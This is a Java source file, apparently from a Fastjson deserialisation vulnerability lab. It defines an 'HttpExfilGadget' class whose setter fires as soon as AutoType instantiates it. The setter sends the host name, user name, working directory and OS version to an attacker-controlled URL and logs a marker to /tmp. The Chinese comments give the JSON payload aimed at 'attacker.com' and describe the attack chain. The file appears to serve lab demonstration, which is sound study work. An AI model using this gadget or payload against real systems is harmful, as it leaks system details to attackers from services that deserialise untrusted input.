package lab.fastjson.vuln;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.util.Map;
import java.util.LinkedHashMap;

/**
 * HTTP 协议 RCE Gadget（数据外带）
 *
 * 利用 Fastjson AutoType 实例化 URL/HttpURLConnection，向攻击者控制的服务器
 * 发送包含敏感数据的 HTTP 请求。这是典型的"无 gadget"利用方式 —— 只使用 JDK
 * 内置类，不需要任何第三方依赖。
 *
 * 攻击链：
 *   {"@type":"lab.fastjson.vuln.HttpExfilGadget","targetUrl":"http://attacker.com/log?data=..."}
 *     → 构造 URL(targetUrl)
 *     → 建立 HttpURLConnection 连接
 *     → 发送 HTTP GET 请求（携带系统信息）
 *     → 攻击者服务器记录请求日志
 */
public class HttpExfilGadget {
    private String targetUrl;
    private String data;
    private Map<String, Object> result = new LinkedHashMap<>();

    public String getTargetUrl() {
        return targetUrl;
    }

    public void setTargetUrl(String targetUrl) {
        this.targetUrl = targetUrl;
        sendRequest();
    }

    public String getData() {
        return data;
    }

    public void setData(String data) {
        this.data = data;
    }

    private void sendRequest() {
        if (targetUrl == null || targetUrl.isEmpty()) {
            return;
        }
        try {
            // 构造携带系统信息的 payload
            String payload = buildPayload();
            String fullUrl = targetUrl + (targetUrl.contains("?") ? "&" : "?") +
                "data=" + URLEncoder.encode(payload, StandardCharsets.UTF_8.name());

            URL url = new URL(fullUrl);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);

            int responseCode = conn.getResponseCode();
            conn.disconnect();

            // 将请求结果写入 marker 文件用于演示验证
            try (java.io.PrintWriter pw = new java.io.PrintWriter(
                    new java.io.FileWriter("/tmp/fastjson-rce-marker.txt", true))) {
                pw.println("[HTTP_EXFIL] Target: " + targetUrl);
                pw.println("[HTTP_EXFIL] Payload: " + payload);
                pw.println("[HTTP_EXFIL] Response Code: " + responseCode);
                pw.println("[HTTP_EXFIL] Time: " + Instant.now());
            }
        } catch (Exception e) {
            throw new IllegalStateException("HTTP request failed", e);
        }
    }

    private String buildPayload() {
        StringBuilder sb = new StringBuilder();
        sb.append("host=").append(System.getenv().containsKey("HOSTNAME") ? System.getenv("HOSTNAME") : "unknown");
        sb.append("&user=").append(System.getProperty("user.name"));
        sb.append("&cwd=").append(System.getProperty("user.dir"));
        sb.append("&os=").append(System.getProperty("os.name")).append("/").append(System.getProperty("os.version"));
        if (data != null && !data.isEmpty()) {
            sb.append("&extra=").append(data);
        }
        return sb.toString();
    }

    @Override
    public String toString() {
        return "HttpExfilGadget{targetUrl='" + targetUrl + "', data='" + data + "'}";
    }
}
